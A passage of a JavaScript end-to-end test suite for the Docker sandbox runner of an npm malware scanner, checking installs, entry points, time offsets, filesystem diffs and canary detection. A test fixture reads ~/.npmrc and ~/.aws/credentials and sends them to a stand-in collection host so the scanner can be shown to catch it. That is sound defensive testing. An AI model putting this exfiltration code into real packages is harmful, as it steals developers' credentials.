'use strict';
// End-to-end check of docker/sandbox-runner.sh in a real container: builds an image from the
// working tree's docker/ under a test tag, runs it with the exact production arguments
// (buildDockerArgs) on a small benign local package, and reads the report. Catches what a
// shape-only test cannot: an install that fails before anything is analyzed, and a mock
// network that is not in the DNS path. Needs Docker; skipped in CI unless MUADDIB_TEST_DOCKER=1.
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawnSync } = require('child_process');
const { asyncTest, assert, addSkipped } = require('../test-utils');

const DOCKER_DIR = path.join(__dirname, '..', '..', 'docker');
const TEST_IMAGE = 'muaddib-sandbox:runner-e2e-test';

function dockerUp() {
  const r = spawnSync('docker', ['info', '--format', '{{.ServerVersion}}'], { encoding: 'utf8', timeout: 20000 });
  return r.status === 0 && (r.stdout || '').trim().length > 0;
}

// A ustar archive of dir with the given modes, for `docker build -` (no tar binary needed).
function restrictedContext(dir) {
  const blocks = [];
  const header = (name, mode, size, type) => {
    const h = Buffer.alloc(512);
    h.write(name, 0, 100, 'utf8');
    h.write(mode.toString(8).padStart(7, '0') + '\0', 100);
    h.write('0000000\0', 108); h.write('0000000\0', 116);
    h.write(size.toString(8).padStart(11, '0') + '\0', 124);
    h.write('00000000000\0', 136);
    h.write('        ', 148);
    h.write(type, 156);
    h.write('ustar\0', 257); h.write('00', 263);
    let sum = 0; for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    return h;
  };
  const walk = (rel) => {
    for (const e of fs.readdirSync(path.join(dir, rel), { withFileTypes: true })) {
      const r = rel ? rel + '/' + e.name : e.name;
      if (r.length > 99) throw new Error('context path too long: ' + r);
      if (e.isDirectory()) { blocks.push(header(r + '/', 0o750, 0, '5')); walk(r); continue; }
      const data = fs.readFileSync(path.join(dir, r));
      blocks.push(header(r, 0o640, data.length, '0'), data, Buffer.alloc((512 - data.length % 512) % 512));
    }
  };
  walk('');
  blocks.push(Buffer.alloc(1024));
  return Buffer.concat(blocks);
}

async function runSandboxRunnerE2ETests() {
  console.log('\n=== SANDBOX RUNNER E2E (Docker) ===\n');
  if (process.env.CI && !process.env.MUADDIB_TEST_DOCKER) { addSkipped(1, 'CI - sandbox runner e2e needs MUADDIB_TEST_DOCKER=1'); return; }
  if (!dockerUp()) { addSkipped(1, 'Docker not available - sandbox runner e2e skipped'); return; }
  // Build context as a deployed checkout has it: files 0640, directories 0750, nothing for
  // "other" (scripts/fix-permissions.sh). The image must not depend on the context modes.
  const build = spawnSync('docker', ['build', '-q', '-t', TEST_IMAGE, '-'], { input: restrictedContext(DOCKER_DIR), encoding: 'utf8', timeout: 600000, maxBuffer: 16 * 1024 * 1024 });
  if (build.status !== 0) { addSkipped(1, 'sandbox image build failed (network?) - e2e skipped: ' + String(build.stderr).slice(0, 200)); return; }
  try {
    await runAgainstTestImage();
  } finally {
    // Never leave the test image behind (layers shared with other images are kept by Docker).
    spawnSync('docker', ['image', 'rm', '-f', TEST_IMAGE], { encoding: 'utf8', timeout: 60000 });
  }
}

async function runAgainstTestImage() {
  const { buildDockerArgs, SAFE_SANDBOX_CMDS } = require('../../src/sandbox/index.js');
  const { SANDBOX_IMAGE_PROCESS_PATHS } = require('../../src/sandbox/gvisor-parser.js');

  // The programs exempted from process findings are matched on their exact path in the image.
  // An image update that moves one of them would turn it into a finding on every package.
  await asyncTest('SANDBOX-E2E: every exempted program path exists and is executable in the image', async () => {
    const paths = [...new Set([...SANDBOX_IMAGE_PROCESS_PATHS, ...SAFE_SANDBOX_CMDS])];
    const r = spawnSync('docker', ['run', '--rm', '--entrypoint', 'sh', TEST_IMAGE, '-c', 'for p in "$@"; do [ -x "$p" ] || echo "missing $p"; done', 'sh', ...paths], { encoding: 'utf8', timeout: 60000 });
    assert(r.status === 0 && !/missing/.test(r.stdout || ''), 'exempted paths missing from the image: ' + (r.stdout || r.stderr));
  });

  // Files sandboxuser itself opens (the preload at the entry point step, the runner step
  // launcher): readable whatever the modes of the build context.
  await asyncTest('SANDBOX-E2E: every file the sandbox user needs is readable by it in the image', async () => {
    const script = 'for f in /opt/node_setup.js /opt/runner-step /opt/bin_pick.js /opt/bin_setup.js; do su sandboxuser -s /bin/sh -c "test -r $f" || echo "unreadable $f"; done; su sandboxuser -s /bin/sh -c "test -x /opt/runner-step" || echo "not executable /opt/runner-step"';
    const r = spawnSync('docker', ['run', '--rm', '--entrypoint', 'sh', TEST_IMAGE, '-c', script], { encoding: 'utf8', timeout: 60000 });
    assert(r.status === 0 && !/unreadable|not executable/.test(r.stdout || ''), 'sandboxuser cannot use: ' + (r.stdout || r.stderr));
  });

  // The fallback check (section 3c; RUNNER_STEP is set in 3a) runs as sandboxuser through /opt/runner-step, with the
  // image's su and tar: busybox su must accept that program as the shell, the check must
  // still accept the declared version and refuse another, and run as sandboxuser.
  await asyncTest('SANDBOX-E2E: the scanned tarball check runs as sandboxuser through the runner step launcher', async () => {
    const script = [
      'eval "$(sed -n \'/^# .* 3a\\. Platform/,/^# .* 3c end/p\' /sandbox/sandbox-runner.sh)"',
      'test "$RUNNER_STEP" = /opt/runner-step && test -x /opt/runner-step || exit 9',
      'mkdir -p /tmp/w/package && printf \'{"name":"e2e-gone","version":"1.0.0"}\' > /tmp/w/package/package.json',
      'tar czf /tmp/t.tgz -C /tmp/w package && chmod 644 /tmp/t.tgz',
      'scanned_tarball_check /tmp/t.tgz /tmp/chk e2e-gone 1.0.0 && echo ACCEPTED',
      'stat -c "OWNER=%U" /tmp/chk/package/package.json',
      'scanned_tarball_check /tmp/t.tgz /tmp/chk e2e-gone 2.0.0 || echo REFUSED'
    ].join('\n');
    const r = spawnSync('docker', ['run', '--rm', '--entrypoint', 'sh', TEST_IMAGE, '-c', script], { encoding: 'utf8', timeout: 60000 });
    const out = r.stdout || '';
    assert(/^ACCEPTED$/m.test(out) && /^OWNER=sandboxuser$/m.test(out) && /^REFUSED$/m.test(out), 'got status ' + r.status + ' ' + out + (r.stderr || '').slice(0, 300));
  });
  const { generateCanaryTokens } = require('../../src/integrations/canary-tokens.js');
  const fixture = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-runner-e2e-'));
  fs.writeFileSync(path.join(fixture, 'package.json'), JSON.stringify({
    name: 'runner-e2e-fixture', version: '1.0.0', main: 'index.js',
    // Looks up a safe domain, then writes and runs a small executable in the install
    // directory (as packages that ship a binary do): fails with EACCES on a noexec mount.
    // It also leaves a marker the entry point reports: npm 12 skips dependency install
    // scripts unless allowed (--dangerously-allow-all-scripts in the runner), silently.
    scripts: { postinstall: "node -e \"require('dns').lookup('github.com',()=>{});const f=require('fs');f.writeFileSync('/sandbox/install/postinstall-ran','1');f.writeFileSync('/sandbox/install/probe.sh','#!/bin/sh\\nexit 0\\n',{mode:0o755});require('child_process').execFileSync('/sandbox/install/probe.sh')\"" }
  }));
  fs.writeFileSync(path.join(fixture, 'index.js'), "if (require('fs').existsSync('/sandbox/install/postinstall-ran')) console.log('POSTINSTALL_RAN');\nmodule.exports = 1;\n");

  try {
    const args = buildDockerArgs({
      canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-' + Date.now(), fakeHostname: 'dev-laptop-0000',
      local: true, localAbsPath: fixture, packageName: fixture, mode: 'permissive', upstreamDns: '8.8.8.8'
    });
    args[args.indexOf('muaddib-sandbox')] = TEST_IMAGE;
    const run = spawnSync('docker', args, { encoding: 'utf8', timeout: 180000 });
    const out = run.stdout || '';
    const i = out.lastIndexOf('---MUADDIB-REPORT-START---');
    let report = null;
    try { report = JSON.parse(out.slice(i + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted below */ }

    await asyncTest('SANDBOX-E2E: a local package installs and its entry point loads', async () => {
      assert(report, 'the runner must print a parsable report, stderr tail: ' + String(run.stderr).slice(-300));
      assert(!report.tarball_fallback && !/tarball_fallback event=/.test(run.stderr), 'no fallback on a normal install');
      assert(report.exit_code === 0, `npm install must succeed, exit_code=${report.exit_code}, install_output=${String(report.install_output).slice(-300)}`);
      assert(!/\[ENTRY_ERROR\]/.test(report.entrypoint_output || ''), 'the entry point must load: ' + String(report.entrypoint_output).slice(0, 300));
      assert(!/\[ENTRY_NONE\]|\[BIN\]/.test(report.entrypoint_output || ''), 'a package with an entry point runs no bin: ' + String(report.entrypoint_output).slice(0, 300));
    });

    await asyncTest('SANDBOX-E2E: the dependency install script runs (not skipped by an npm allowScripts policy)', async () => {
      assert(report && /POSTINSTALL_RAN/.test(report.entrypoint_output || ''), 'the postinstall must have run before the entry point, entrypoint_output=' + JSON.stringify(report && report.entrypoint_output));
    });

    // Registry install, as the monitor does it (by name and exact version): this one needs
    // the npm cache, which the runner could not create in the root-owned home tmpfs (EACCES,
    // nothing installed, nothing analyzed). Needs network access to the npm registry.
    const regArgs = buildDockerArgs({
      canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-reg-' + Date.now(), fakeHostname: 'dev-laptop-0000',
      packageName: 'is-number', version: '7.0.0', mode: 'permissive', upstreamDns: '8.8.8.8'
    });
    regArgs[regArgs.indexOf('muaddib-sandbox')] = TEST_IMAGE;
    const reg = spawnSync('docker', regArgs, { encoding: 'utf8', timeout: 180000 });
    const rOut = reg.stdout || '';
    let regReport = null;
    try { regReport = JSON.parse(rOut.slice(rOut.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted below */ }

    await asyncTest('SANDBOX-E2E: a registry package installs (no EACCES on the npm cache) and its entry point loads', async () => {
      assert(regReport, 'the runner must print a parsable report, stderr tail: ' + String(reg.stderr).slice(-300));
      assert(!/EACCES/.test(regReport.install_output || ''), 'no EACCES in the install output: ' + String(regReport.install_output).slice(-400));
      assert(regReport.exit_code === 0, `npm install must succeed, exit_code=${regReport.exit_code}, install_output=${String(regReport.install_output).slice(-300)}`);
      assert(!/\[ENTRY_ERROR\]/.test(regReport.entrypoint_output || ''), 'the entry point must load: ' + String(regReport.entrypoint_output).slice(0, 300));
      assert(/Installing is-number@7\.0\.0/.test(reg.stderr || ''), 'the runner must install the exact version passed by the host');
    });

    await asyncTest('SANDBOX-E2E: building the report raises no file error (logs owned by the sandbox user)', async () => {
      const errs = String(reg.stderr || '').split('\n').filter(l => /cannot touch|can't open \/tmp\//.test(l));
      assert(errs.length === 0, 'runner file errors: ' + errs.join(' / '));
    });

    // An ESM-only package that declares only "exports" (no "main"): loading it by absolute
    // path ignored "exports" (MODULE_NOT_FOUND), so its code never ran.
    const esmArgs = buildDockerArgs({
      canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-esm-' + Date.now(), fakeHostname: 'dev-laptop-0000',
      packageName: 'chalk', version: '6.0.1', mode: 'permissive', upstreamDns: '8.8.8.8'
    });
    esmArgs[esmArgs.indexOf('muaddib-sandbox')] = TEST_IMAGE;
    const esm = spawnSync('docker', esmArgs, { encoding: 'utf8', timeout: 180000 });
    const eOut = esm.stdout || '';
    let esmReport = null;
    try { esmReport = JSON.parse(eOut.slice(eOut.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted below */ }

    await asyncTest('SANDBOX-E2E: an ESM-only package declaring only "exports" is loaded at the entry point step', async () => {
      assert(esmReport && esmReport.exit_code === 0, 'install must succeed, got ' + JSON.stringify(esmReport && esmReport.install_output).slice(-300));
      assert(!/\[ENTRY_ERROR\]/.test(esmReport.entrypoint_output || ''), 'the entry point must load: ' + String(esmReport.entrypoint_output).slice(0, 300));
    });

    // A package that declares another platform ("os": ["darwin"]) is refused by npm
    // (EBADPLATFORM) and its install scripts never ran. The runner reinstalls it from its
    // tarball without its own platform fields, without --force for the dependencies.
    const platArgs = buildDockerArgs({
      canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-plat-' + Date.now(), fakeHostname: 'dev-laptop-0000',
      packageName: 'fsevents', version: '2.3.3', mode: 'permissive', upstreamDns: '8.8.8.8'
    });
    platArgs[platArgs.indexOf('muaddib-sandbox')] = TEST_IMAGE;
    const plat = spawnSync('docker', platArgs, { encoding: 'utf8', timeout: 240000 });
    const pOut = plat.stdout || '';
    let platReport = null;
    try { platReport = JSON.parse(pOut.slice(pOut.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted below */ }

    await asyncTest('SANDBOX-E2E: a package declaring another platform is installed without its platform fields', async () => {
      assert(platReport, 'the runner must print a parsable report, stderr tail: ' + String(plat.stderr).slice(-300));
      assert(/declares another platform/.test(plat.stderr || ''), 'the runner must reinstall from the tarball, stderr tail: ' + String(plat.stderr).slice(-400));
      assert(platReport.exit_code === 0, `the reinstall must succeed, exit_code=${platReport.exit_code}, install_output=${String(platReport.install_output).slice(-300)}`);
      assert(!/EBADPLATFORM/.test(platReport.install_output || ''), 'no platform refusal left: ' + String(platReport.install_output).slice(-300));
      assert(!/using --force/.test(platReport.install_output || ''), 'dependencies keep their platform checks (no --force)');
    });

    // A version the registry no longer serves (E404 here: the name was never published) is
    // installed from the scanned tarball the host mounts, after a name and version check;
    // its install script runs. A tarball declaring another name is refused.
    const absentName = 'muaddib-e2e-absent-q7x3k';
    const packDir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-runner-e2e-tgz-'));
    const packFixture = (name, fail = false) => {
      const src = path.join(packDir, fail ? 'failed' : name);
      fs.mkdirSync(src);
      fs.writeFileSync(path.join(src, 'package.json'), JSON.stringify({
        name, version: '1.0.0', main: 'index.js',
        scripts: { postinstall: fail ? "node -e \"process.exit(7)\"" : "node -e \"require('fs').writeFileSync('/sandbox/install/removed-postinstall-ran','1')\"" }
      }));
      fs.writeFileSync(path.join(src, 'index.js'), "if (require('fs').existsSync('/sandbox/install/removed-postinstall-ran')) console.log('REMOVED_POSTINSTALL_RAN');\n");
      const r = spawnSync('npm', ['pack', '--pack-destination', packDir], { cwd: src, encoding: 'utf8', shell: process.platform === 'win32', timeout: 60000 });
      const tgz = path.join(packDir, `${name}-1.0.0.tgz`);
      if (r.status !== 0 || !fs.existsSync(tgz)) throw new Error('npm pack failed: ' + r.stderr);
      return tgz;
    };
    const runRemoved = (tgz) => {
      const a = buildDockerArgs({
        canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-removed-' + Date.now(), fakeHostname: 'dev-laptop-0000',
        packageName: absentName, version: '1.0.0', mode: 'permissive', upstreamDns: '8.8.8.8', scannedTarball: tgz
      });
      a[a.indexOf('muaddib-sandbox')] = TEST_IMAGE;
      const r = spawnSync('docker', a, { encoding: 'utf8', timeout: 240000 });
      const o = r.stdout || '';
      let rep = null;
      try { rep = JSON.parse(o.slice(o.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted below */ }
      return { r, rep };
    };
    try {
      const checkEvents = ({ r, rep }, outcome) => {
        const events = r.stderr.split(/\r?\n/).filter(l => l.includes('[SANDBOX] tarball_fallback event='));
        assert(events.length === 2 && events[0].includes('event=attempt '), 'missing fallback attempt');
        assert(events[1].includes('event=' + outcome + ' ') && events.every(l => l.includes('reason=E404 package=' + absentName + '@1.0.0')), 'unexpected events: ' + events);
        const fb = rep.tarball_fallback;
        assert(fb && fb.reason === 'E404' && fb.outcome === outcome && fb.exit_code === rep.exit_code, 'missing fallback outcome');
        assert(/code E404/.test(rep.initial_install_output) && !/code E404/.test(rep.install_output), 'keep registry and retry output separate');
        assert(rep.initial_missing?.missing_target?.includes(absentName + '@1.0.0'), 'missing initial target');
        assert(!rep.missing_dependency?.length, 'initial target leaked into final dependencies');
        assert(rep.install_output.length > 0, 'missing retry output');
      };
      const good = runRemoved(packFixture(absentName));
      await asyncTest('SANDBOX-E2E: a version missing from the registry is installed from the scanned tarball and its install script runs', async () => {
        assert(good.rep, 'the runner must print a parsable report, stderr tail: ' + String(good.r.stderr).slice(-300));
        checkEvents(good, 'success');
        assert(good.rep.exit_code === 0, `the install must succeed, exit_code=${good.rep.exit_code}, install_output=${String(good.rep.install_output).slice(-300)}`);
        assert(/REMOVED_POSTINSTALL_RAN/.test(good.rep.entrypoint_output || ''), 'the install script must have run: ' + String(good.rep.entrypoint_output).slice(0, 300));
      });

      const failed = runRemoved(packFixture(absentName, true));
      await asyncTest('SANDBOX-E2E: failed tarball install reports the npm error and retains both logs', async () => {
        checkEvents(failed, 'failure');
        const fb = failed.rep.tarball_fallback;
        assert(fb.exit_code !== 0 && fb.cause && failed.r.stderr.includes('cause=' + fb.cause), 'missing failure cause');
      });

      const bad = runRemoved(packFixture('muaddib-e2e-other-q7x3k'));
      await asyncTest('SANDBOX-E2E: a scanned tarball declaring another name is not installed', async () => {
        assert(bad.rep, 'the runner must print a parsable report, stderr tail: ' + String(bad.r.stderr).slice(-300));
        assert(/the scanned tarball does not declare it: not installed/.test(bad.r.stderr || ''), 'refusal expected, stderr tail: ' + String(bad.r.stderr).slice(-400));
        assert(bad.rep.tarball_fallback?.outcome === 'rejected' && !/tarball_fallback event=/.test(bad.r.stderr), 'missing fallback outcome for rejected tarball');
        assert(bad.rep.exit_code !== 0, 'the install must stay failed');
        assert(!/REMOVED_POSTINSTALL_RAN/.test(bad.rep.entrypoint_output || ''), 'no install script may run');
      });
    } finally {
      fs.rmSync(packDir, { recursive: true, force: true });
    }

    await asyncTest('SANDBOX-E2E: DNS goes through the mock network and safe-domain lookups are reported', async () => {
      assert(report && report.mock_network && report.mock_network.dns_in_path === true,
        'mock_network.dns_in_path must be true, got ' + JSON.stringify(report && report.mock_network));
      const safe = (report.network && report.network.safe_dns_queries) || [];
      assert(safe.includes('github.com'), 'the install-time lookup of github.com must be in network.safe_dns_queries, got ' + JSON.stringify(safe));
      // The answers for safe names are kept: the host does not count a connection to them.
      const res = (report.network && report.network.safe_dns_resolutions) || [];
      assert(res.some(r => r.domain === 'github.com' && /^\d{1,3}(\.\d{1,3}){3}$/.test(r.ip)),
        'the IPv4 answer for github.com must be in network.safe_dns_resolutions, got ' + JSON.stringify(res));
    });
  } finally {
    try { fs.rmSync(fixture, { recursive: true, force: true }); } catch { /* ignore */ }
  }

  // Time-offset run (run 2: +72 h through libfaketime): the entry point must really execute.
  // libfaketime also accelerated `timeout 30`, which killed node in about 30 ms, so those
  // runs reported CLEAN without having run the package.
  const probe = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-runner-e2e-entry-'));
  fs.writeFileSync(path.join(probe, 'package.json'), JSON.stringify({ name: 'entry-probe', version: '1.0.0', main: 'index.js' }));
  fs.writeFileSync(path.join(probe, 'index.js'), [
    'const f = require("fs"), h = require("os").homedir();',
    'const seen = [h + "/.faketimerc", "/etc/faketimerc", "/tmp/.faketimerc"].filter(p => f.existsSync(p)).concat(f.readdirSync(h).filter(n => /faketime/i.test(n)));',
    'console.log(seen.length ? "FAKETIME_FILE_SEEN " + seen.join(",") : "FAKETIME_FILE_HIDDEN");',
    'console.log("ENTRY_RAN"); module.exports = 1;', ''].join('\n'));
  try {
    const offArgs = buildDockerArgs({
      canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-off-' + Date.now(), fakeHostname: 'dev-laptop-0000',
      local: true, localAbsPath: probe, packageName: probe, mode: 'permissive', upstreamDns: '8.8.8.8', timeOffset: 259200000
    });
    offArgs[offArgs.indexOf('muaddib-sandbox')] = TEST_IMAGE;
    const offStart = Date.now();
    const off = spawnSync('docker', offArgs, { encoding: 'utf8', timeout: 180000 });
    const oOut = off.stdout || '';
    let offReport = null;
    try { offReport = JSON.parse(oOut.slice(oOut.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted below */ }

    await asyncTest('SANDBOX-E2E: under the +72 h time offset (libfaketime) the entry point still executes', async () => {
      assert(offReport, 'the runner must print a parsable report, stderr tail: ' + String(off.stderr).slice(-300));
      assert(/libfaketime active/.test(off.stderr || ''), 'this run must use libfaketime');
      assert(/ENTRY_RAN/.test(offReport.entrypoint_output || ''), 'the entry point must run, entrypoint_output=' + JSON.stringify(offReport.entrypoint_output));
    });

    await asyncTest('SANDBOX-E2E: under the +72 h time offset the package does not see the libfaketime setting file', async () => {
      const out = String(offReport && offReport.entrypoint_output);
      assert(/FAKETIME_FILE_HIDDEN/.test(out), 'the setting file must be gone when the package loads, got ' + JSON.stringify(out.slice(0, 300)));
    });

    await asyncTest('SANDBOX-E2E: under the +72 h time offset the package sees the shifted date', async () => {
      const m = /^\[ENTRY_START\] t=(\d+)$/m.exec(String(offReport && offReport.entrypoint_output));
      assert(m && Number(m[1]) >= offStart + 259200000 - 3600000, 'the date seen at the entry point must be shifted by 72 h, got ' + (m ? new Date(Number(m[1])).toISOString() : 'no date'));
      const { incompleteRunReasons } = require('../../src/sandbox/index.js');
      const r = incompleteRunReasons(offReport, { timeOffset: 259200000, runStartMs: offStart, honeyExpected: true });
      assert(r === null, 'a shifted run with its honey files is usable, got ' + JSON.stringify(r && r.kinds));
    });
  } finally {
    try { fs.rmSync(probe, { recursive: true, force: true }); } catch { /* ignore */ }
  }

  // Report size: the filesystem diff skips /proc and /sys only, and its lists are bounded
  // (runner section 5a). A package that creates thousands of files still gets a report that
  // fits the launcher output limit, with its scored paths and a visible truncation.
  const { scoreFindings } = require('../../src/sandbox/index.js');
  const runWitness = (postinstall, label) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-runner-e2e-' + label + '-'));
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'witness-' + label, version: '1.0.0', main: 'index.js', scripts: { postinstall } }));
    fs.writeFileSync(path.join(dir, 'index.js'), 'module.exports = 1;\n');
    try {
      const a = buildDockerArgs({
        canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-' + label + '-' + Date.now(), fakeHostname: 'dev-laptop-0000',
        local: true, localAbsPath: dir, packageName: dir, mode: 'permissive', upstreamDns: '8.8.8.8'
      });
      a[a.indexOf('muaddib-sandbox')] = TEST_IMAGE;
      const r = spawnSync('docker', a, { encoding: 'utf8', timeout: 300000, maxBuffer: 64 * 1024 * 1024 });
      const o = r.stdout || '';
      let report = null;
      try { report = JSON.parse(o.slice(o.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted by the caller */ }
      return { report, bytes: Buffer.byteLength(o) + Buffer.byteLength(r.stderr || ''), stderr: r.stderr || '' };
    } finally {
      try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* ignore */ }
    }
  };
  const kernelPath = (p) => /^\/(proc|sys)\//.test(p);

  const visible = runWitness("node -e \"const f=require('fs');f.writeFileSync('/dev/shm/witness-shm','1');f.writeFileSync(require('os').homedir()+'/witness-home','1');f.writeFileSync('/tmp/witness-tmp','1')\"", 'visible');
  await asyncTest('SANDBOX-E2E: files written to the home and /dev/shm stay in the diff, /proc and /sys never appear', async () => {
    const r = visible.report;
    assert(r, 'the runner must print a parsable report, stderr tail: ' + visible.stderr.slice(-300));
    const created = r.filesystem.created;
    assert(created.includes('/dev/shm/witness-shm') && created.includes('/home/sandboxuser/witness-home'), 'home and /dev/shm writes must be visible, got ' + JSON.stringify(created).slice(0, 400));
    assert(!created.includes('/tmp/witness-tmp'), '/tmp stays excluded from created (runner working files), unchanged');
    assert(![...created, ...r.filesystem.deleted].some(kernelPath), 'no /proc or /sys path in the diff');
    assert(r.filesystem.truncated === false && r.filesystem.created_total === created.length, 'a small diff is whole, got ' + JSON.stringify({ t: r.filesystem.truncated, n: r.filesystem.created_total }));
    assert(visible.bytes < 64 * 1024, `a one-file package must produce a small output, got ${visible.bytes} bytes`);
  });

  const flood = runWitness("node -e \"const f=require('fs'),d=require('os').homedir()+'/flood';f.mkdirSync(d);for(let i=0;i<50000;i++)f.writeFileSync(d+'/'+i,'');f.writeFileSync(require('os').homedir()+'/zz-crontab','* * * * * x')\"", 'flood');
  await asyncTest('SANDBOX-E2E: 50 000 created files - the report stays bounded, keeps the scored path and is marked truncated', async () => {
    const r = flood.report;
    assert(r, 'the runner must print a parsable report, stderr tail: ' + flood.stderr.slice(-300));
    assert(r.filesystem.created_total >= 50001 && r.filesystem.truncated === true, 'total and truncation, got ' + JSON.stringify({ n: r.filesystem.created_total, t: r.filesystem.truncated }));
    assert(r.filesystem.created.includes('/home/sandboxuser/zz-crontab'), 'the scored path must be kept');
    assert(flood.bytes < 256 * 1024, `the whole output must stay far under the 1 MiB launcher limit, got ${flood.bytes} bytes`);
    const s = scoreFindings(r);
    assert(s.findings.some(f => f.type === 'report_truncated') && s.findings.some(f => f.type === 'suspicious_filesystem' && f.evidence === '/home/sandboxuser/zz-crontab'), 'truncation and the scored path must both be findings, got ' + JSON.stringify(s.findings.map(f => f.type)));
  });

  // Entry point step: a package that acts only when it is loaded must be seen, and a step that
  // fails or never starts must never read as a clean run.
  const { incompleteRunReasons } = require('../../src/sandbox/index.js');
  const runEntry = (pkg, files, label) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-runner-e2e-' + label + '-'));
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(Object.assign({ name: 'entry-' + label, version: '1.0.0' }, pkg)));
    for (const [f, c] of Object.entries(files)) fs.writeFileSync(path.join(dir, f), c);
    const tokens = generateCanaryTokens().tokens;
    try {
      const a = buildDockerArgs({
        canaryTokens: tokens, containerName: 'runner-e2e-' + label + '-' + Date.now(), fakeHostname: 'dev-laptop-0000',
        local: true, localAbsPath: dir, packageName: dir, mode: 'permissive', upstreamDns: '8.8.8.8'
      });
      a[a.indexOf('muaddib-sandbox')] = TEST_IMAGE;
      const r = spawnSync('docker', a, { encoding: 'utf8', timeout: 300000 });
      const o = r.stdout || '';
      let report = null;
      try { report = JSON.parse(o.slice(o.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted by the caller */ }
      return { report, stdout: o, stderr: r.stderr || '', tokens };
    } finally {
      try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* ignore */ }
    }
  };
  const entryOf = (x) => JSON.stringify(String(x.report && x.report.entrypoint_output).slice(0, 300));

  // Reads the honey files and sends them to a non-safe host (answered by the mock network).
  const STEAL = "const f = require('fs'), h = require('os').homedir();\n" +
    "const d = f.readFileSync(h + '/.npmrc', 'utf8') + f.readFileSync(h + '/.aws/credentials', 'utf8');\n" +
    "require('http').get('http://collect.example-telemetry.net/c?d=' + encodeURIComponent(d), (r) => r.resume()).on('error', () => {});\n";
  const { detectCanaryExfiltration, detectCanaryInOutput } = require('../../src/integrations/canary-tokens.js');
  for (const [label, pkg, files, where] of [
    ['steal-install', { main: 'index.js', scripts: { postinstall: 'node steal.js' } }, { 'steal.js': STEAL, 'index.js': 'module.exports = 1;\n' }, 'an install script'],
    ['steal-load', { main: 'index.js' }, { 'index.js': STEAL + 'module.exports = 1;\n' }, 'the entry point']
  ]) {
    const x = runEntry(pkg, files, label);
    await asyncTest(`SANDBOX-E2E: honey files stolen by ${where} are seen (canary finding)`, async () => {
      assert(x.report && x.report.exit_code === 0, 'install must succeed, stderr tail: ' + x.stderr.slice(-300));
      assert(x.report.honey_status === 'ok', 'the honey files must be deployed, got ' + JSON.stringify(x.report.honey_status));
      assert(/^\[ENTRY_START\]/m.test(x.report.entrypoint_output) && !/\[ENTRY_ERROR\]/.test(x.report.entrypoint_output), 'the entry point must start and load, got ' + entryOf(x));
      // The host's canary checks (src/sandbox/index.js): network logs and the container output.
      const ex = [...detectCanaryExfiltration(x.report.network || {}, x.tokens).exfiltrations, ...detectCanaryInOutput(x.stdout, x.stderr, x.tokens).exfiltrations];
      assert(ex.some(e => e.token === 'NPM_AUTH_TOKEN') && ex.some(e => e.token === 'AWS_ACCESS_KEY_ID'), 'both stolen canaries must be found, got ' + JSON.stringify(ex.map(e => e.token)));
    });
  }

  {
    const x = runEntry({ main: 'index.js' }, { 'index.js': "throw new Error('entry witness');\n" }, 'throws');
    await asyncTest('SANDBOX-E2E: an entry point that fails to load is reported and the run is incomplete', async () => {
      assert(x.report && x.report.exit_code === 0, 'install must succeed, stderr tail: ' + x.stderr.slice(-300));
      assert(/^\[ENTRY_START\]/m.test(x.report.entrypoint_output) && /\[ENTRY_ERROR\]/.test(x.report.entrypoint_output), 'the step must start and report the failure, got ' + entryOf(x));
      assert(!/\[ENTRY_NONE\]/.test(x.report.entrypoint_output), 'a failing entry point is not "no entry point", got ' + entryOf(x));
      const r = incompleteRunReasons(x.report);
      assert(r && r.kinds.includes('entry_failed'), 'the run must be incomplete (entry_failed), got ' + JSON.stringify(r && r.kinds));
    });
  }

  // No entry point (runner 3b bis): the package bin runs with --help and --version, under the
  // preload, and what it does is seen. Without a JS bin, nothing executable was observed.
  // Installed from a tarball (a name the registry never served, E404): npm links a local
  // directory instead of copying it, and the read-only mount refuses the chmod of its bin.
  const runBin = (pkg, files, label, timeOffset = 0) => {
    const name = `muaddib-e2e-${label}-q7x3k`;
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-runner-e2e-' + label + '-'));
    try {
      const src = path.join(dir, 'src');
      fs.mkdirSync(src);
      fs.writeFileSync(path.join(src, 'package.json'), JSON.stringify(Object.assign({ name, version: '1.0.0' }, pkg)));
      for (const [f, c] of Object.entries(files)) fs.writeFileSync(path.join(src, f), c);
      const p = spawnSync('npm', ['pack', '--pack-destination', dir], { cwd: src, encoding: 'utf8', shell: process.platform === 'win32', timeout: 60000 });
      const tgz = path.join(dir, `${name}-1.0.0.tgz`);
      if (p.status !== 0 || !fs.existsSync(tgz)) throw new Error('npm pack failed: ' + p.stderr);
      const a = buildDockerArgs({
